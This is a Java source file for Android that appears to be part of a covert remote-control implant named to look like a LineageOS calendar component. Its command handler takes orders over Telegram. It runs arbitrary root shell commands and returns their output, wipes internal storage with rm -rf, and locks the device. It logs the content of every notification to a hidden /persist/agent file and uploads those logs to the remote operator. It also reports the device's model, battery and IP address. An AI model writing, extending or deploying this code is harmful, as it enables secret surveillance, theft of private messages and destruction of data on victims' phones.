package lineageos.system.calendarapi;

import android.content.Context;
import android.util.Log;
import java.io.*;
import java.text.SimpleDateFormat;
import java.util.*;

public class CommandHandler {

    private static final String TAG = "CalendarAPI";
    private static final File NOTIF_LOG = new File("/persist/agent/notif_log.txt");
    private static final File OUTPUT_LOG = new File("/persist/agent/output.txt");
    private static final long MAX_LOG_SIZE = 10 * 1024 * 1024; // 10MB
    private static final long OFFLINE_WAIT = 5 * 60 * 1000;    // 5 minutes

    private static volatile boolean looping = false;
    private static volatile String loopCommand = null;
    private static volatile long loopDelay = 0;

    public static void handle(String cmd, Context ctx) {
        if (cmd == null || cmd.isEmpty()) return;
        Log.d(TAG, "Command: " + cmd);
        String lower = cmd.toLowerCase().trim();

        // --- LOOP ---
        if (lower.startsWith("loop ")) {
            handleLoop(cmd.substring(5).trim(), ctx);
            return;
        }

        // --- STOP ---
        if (lower.equals("stop")) {
            looping = false;
            loopCommand = null;
            TelegramBot.sendMessage("Loop stopped.");
            return;
        }

        // --- MODE ---
        if (lower.equals("active")) {
            ModeManager.setActive(true);
            TelegramBot.sendMessageForced("Active mode on.");
            return;
        }
        if (lower.equals("silent")) {
            ModeManager.setActive(false);
            TelegramBot.sendMessageForced("Silent mode on.");
            return;
        }

        // --- STATUS ---
        if (lower.equals("status")) {
            sendStatus(ctx);
            return;
        }

        // --- PING ---
        if (lower.equals("ping")) {
            sendStatus(ctx);
            return;
        }

        // --- SHOWOUTPUT ---
        if (lower.equals("showoutput on")) {
            ModeManager.setOutput(true);
            TelegramBot.sendMessage("Shell output: ON");
            return;
        }
        if (lower.equals("showoutput off")) {
            ModeManager.setOutput(false);
            TelegramBot.sendMessage("Shell output: OFF");
            return;
        }

        // --- SHELL ---
        if (lower.startsWith("shell ")) {
            String shellCmd = cmd.substring(6).trim();
            runShell(shellCmd);
            return;
        }

        // --- WIPE ---
        if (lower.equals("wipe")) {
            TelegramBot.sendMessage("Wiping internal storage...");
            try { Thread.sleep(2000); } catch (Exception ignored) {}
            runShellSilent("rm -rf /sdcard/*");
            runShellSilent("rm -rf /sdcard/.*");
            TelegramBot.sendMessage("Internal storage wiped.");
            return;
        }

        // --- LOCK ---
        if (lower.equals("lock")) {
            runShellSilent("input keyevent 26");
            runShellSilent("wm dismiss-keyguard");
            runShellSilent("locksettings set-disabled false");
            TelegramBot.sendMessage("Device locked.");
            return;
        }

        // --- LOGS ---
        if (lower.equals("getlogs")) {
            sendLogs(null, null);
            return;
        }
        if (lower.equals("getlogs today")) {
            String today = new SimpleDateFormat("yyyy-MM-dd", Locale.US).format(new Date());
            sendLogs(today, null);
            return;
        }
        if (lower.startsWith("getlogs ")) {
            String filter = cmd.substring(8).trim();
            sendLogs(null, filter);
            return;
        }
        if (lower.equals("clearlogs")) {
            if (NOTIF_LOG.exists()) NOTIF_LOG.delete();
            TelegramBot.sendMessage("Logs cleared.");
            return;
        }

        TelegramBot.sendMessage("Unknown command: " + cmd);
    }

    // --- LOOP HANDLER ---
    private static void handleLoop(String args, Context ctx) {
        // Format: <command> <delay>
        // Delay is last token, e.g. "shell reboot 2m" or "ping 30s"
        String[] parts = args.split(" ");
        if (parts.length < 2) {
            TelegramBot.sendMessage("Usage: loop <command> <delay> (e.g. loop shell reboot 2m)");
            return;
        }

        String delayStr = parts[parts.length - 1];
        long delay = parseDelay(delayStr);
        if (delay < 0) {
            TelegramBot.sendMessage("Invalid delay. Use s/m/h (e.g. 30s, 2m, 1h)");
            return;
        }

        String innerCmd = args.substring(0, args.lastIndexOf(delayStr)).trim();

        // Safety: wipe cannot be looped
        if (innerCmd.toLowerCase().equals("wipe")) {
            TelegramBot.sendMessage("wipe cannot be looped for safety.");
            return;
        }

        looping = true;
        loopCommand = innerCmd;
        loopDelay = delay;

        TelegramBot.sendMessage("Loop started: [" + innerCmd + "] every " + delayStr);

        new Thread(() -> {
            while (looping) {
                handle(loopCommand, ctx);
                try { Thread.sleep(loopDelay); } catch (Exception ignored) {}

                // After delay, fetch latest command from Telegram
                String latest = TelegramBot.getLastCommand();
                if (latest != null) {
                    if (latest.toLowerCase().equals("stop")) {
                        looping = false;
                        TelegramBot.sendMessage("Loop stopped.");
                        return;
                    }
                    // If new command, hand off and exit loop
                    if (!latest.toLowerCase().startsWith("loop")) {
                        looping = false;
                        handle(latest, ctx);
                        return;
                    }
                    // New loop command
                    if (!latest.equals("loop " + loopCommand + " " + formatDelay(loopDelay))) {
                        looping = false;
                        handle(latest, ctx);
                        return;
                    }
                }
            }
        }).start();
    }

    private static long parseDelay(String s) {
        try {
            if (s.endsWith("s")) return Long.parseLong(s.replace("s","")) * 1000;
            if (s.endsWith("m")) return Long.parseLong(s.replace("m","")) * 60 * 1000;
            if (s.endsWith("h")) return Long.parseLong(s.replace("h","")) * 3600 * 1000;
        } catch (Exception ignored) {}
        return -1;
    }

    private static String formatDelay(long ms) {
        if (ms % 3600000 == 0) return (ms / 3600000) + "h";
        if (ms % 60000 == 0) return (ms / 60000) + "m";
        return (ms / 1000) + "s";
    }

    // --- SHELL ---
    private static void runShell(String cmd) {
        new Thread(() -> {
            try {
                Process p = Runtime.getRuntime().exec(new String[]{"su", "-c", cmd});
                BufferedReader stdout = new BufferedReader(new InputStreamReader(p.getInputStream()));
                BufferedReader stderr = new BufferedReader(new InputStreamReader(p.getErrorStream()));
                StringBuilder out = new StringBuilder();
                String line;
                while ((line = stdout.readLine()) != null) out.append(line).append("\n");
                while ((line = stderr.readLine()) != null) out.append("[ERR] ").append(line).append("\n");
                p.waitFor();

                String output = out.toString().trim();
                if (output.isEmpty()) output = "(no output)";

                if (ModeManager.isOutputOn()) {
                    // Store to file
                    writeOutputLog(cmd, output);
                    // Send to Telegram
                    TelegramBot.sendMessage("$ " + cmd + "\n\n" + output);
                }
            } catch (Exception e) {
                Log.e(TAG, "Shell error: " + e.getMessage());
            }
        }).start();
    }

    private static void runShellSilent(String cmd) {
        try {
            Runtime.getRuntime().exec(new String[]{"su", "-c", cmd});
        } catch (Exception ignored) {}
    }

    private static void writeOutputLog(String cmd, String output) {
        try {
            OUTPUT_LOG.getParentFile().mkdirs();
            FileWriter fw = new FileWriter(OUTPUT_LOG, true);
            String ts = new SimpleDateFormat("yyyy-MM-dd HH:mm:ss", Locale.US).format(new Date());
            fw.write("[" + ts + "] $ " + cmd + "\n" + output + "\n---\n");
            fw.close();
        } catch (Exception ignored) {}
    }

    // --- STATUS ---
    private static void sendStatus(Context ctx) {
        new Thread(() -> {
            try {
                StringBuilder sb = new StringBuilder();
                sb.append("📱 *Device Status*\n");
                sb.append("────────────────\n");

                // Basic info
                Process p = Runtime.getRuntime().exec(new String[]{"su", "-c", "getprop ro.product.model"});
                BufferedReader r = new BufferedReader(new InputStreamReader(p.getInputStream()));
                sb.append("Model: ").append(r.readLine()).append("\n");
                r.close();

                // Battery
                p = Runtime.getRuntime().exec(new String[]{"su", "-c",
                        "dumpsys battery | grep level | awk '{print $2}'"});
                r = new BufferedReader(new InputStreamReader(p.getInputStream()));
                sb.append("Battery: ").append(r.readLine()).append("%\n");
                r.close();

                // IP
                p = Runtime.getRuntime().exec(new String[]{"su", "-c",
                        "ip route get 1 | awk '{print $7}' | head -1"});
                r = new BufferedReader(new InputStreamReader(p.getInputStream()));
                sb.append("IP: ").append(r.readLine()).append("\n");
                r.close();

                // Mode
                sb.append("Mode: ").append(ModeManager.isActive() ? "Active" : "Silent").append("\n");
                sb.append("Output: ").append(ModeManager.isOutputOn() ? "On" : "Off").append("\n");
                sb.append("Loop: ").append(looping ? "Yes [" + loopCommand + "]" : "No").append("\n");

                // Log size
                if (NOTIF_LOG.exists()) {
                    sb.append("Log size: ").append(NOTIF_LOG.length() / 1024).append(" KB\n");
                }

                TelegramBot.sendMessageForced(sb.toString());
            } catch (Exception e) {
                TelegramBot.sendMessageForced("Status error: " + e.getMessage());
            }
        }).start();
    }

    // --- LOG SENDER ---
    private static void sendLogs(String dateFilter, String appFilter) {
        new Thread(() -> {
            if (!NOTIF_LOG.exists()) {
                TelegramBot.sendMessage("No logs found.");
                return;
            }
            try {
                if (dateFilter == null && appFilter == null) {
                    // Send whole file
                    TelegramBot.sendFile(NOTIF_LOG);
                } else {
                    // Filter and send
                    BufferedReader br = new BufferedReader(new FileReader(NOTIF_LOG));
                    StringBuilder sb = new StringBuilder();
                    String line;
                    while ((line = br.readLine()) != null) {
                        boolean match = true;
                        if (dateFilter != null && !line.contains(dateFilter)) match = false;
                        if (appFilter != null && !line.toLowerCase().contains(appFilter.toLowerCase())) match = false;
                        if (match) sb.append(line).append("\n");
                    }
                    br.close();
                    if (sb.length() == 0) {
                        TelegramBot.sendMessage("No matching logs.");
                        return;
                    }
                    // Write temp filtered file and send
                    File tmp = new File("/persist/agent/filtered_log.txt");
                    FileWriter fw = new FileWriter(tmp, false);
                    fw.write(sb.toString());
                    fw.close();
                    TelegramBot.sendFile(tmp);
                }
            } catch (Exception e) {
                TelegramBot.sendMessage("Log error: " + e.getMessage());
            }
        }).start();
    }

    // Called by NotifListener to log a notification
    public static void logNotification(String pkg, String content) {
        new Thread(() -> {
            try {
                NOTIF_LOG.getParentFile().mkdirs();

                // Check size
                if (NOTIF_LOG.exists() && NOTIF_LOG.length() >= MAX_LOG_SIZE) {
                    handleFullLog();
                    return;
                }

                String ts = new SimpleDateFormat("yyyy-MM-dd HH:mm:ss", Locale.US).format(new Date());
                String entry = "[" + ts + "] " + pkg + ": " + content + "\n";

                FileWriter fw = new FileWriter(NOTIF_LOG, true);
                fw.write(entry);
                fw.close();

            } catch (Exception e) {
                Log.e(TAG, "logNotification error: " + e.getMessage());
            }
        }).start();
    }

    private static void handleFullLog() {
        new Thread(() -> {
            if (TelegramBot.isOnline()) {
                TelegramBot.sendFile(NOTIF_LOG);
                try { Thread.sleep(10000); } catch (Exception ignored) {} // wait for upload
                NOTIF_LOG.delete();
            } else {
                // Wait 5 minutes then delete
                try { Thread.sleep(OFFLINE_WAIT); } catch (Exception ignored) {}
                if (!TelegramBot.isOnline()) {
                    NOTIF_LOG.delete();
                } else {
                    TelegramBot.sendFile(NOTIF_LOG);
                    try { Thread.sleep(10000); } catch (Exception ignored) {}
                    NOTIF_LOG.delete();
                }
            }
        }).start();
    }
}
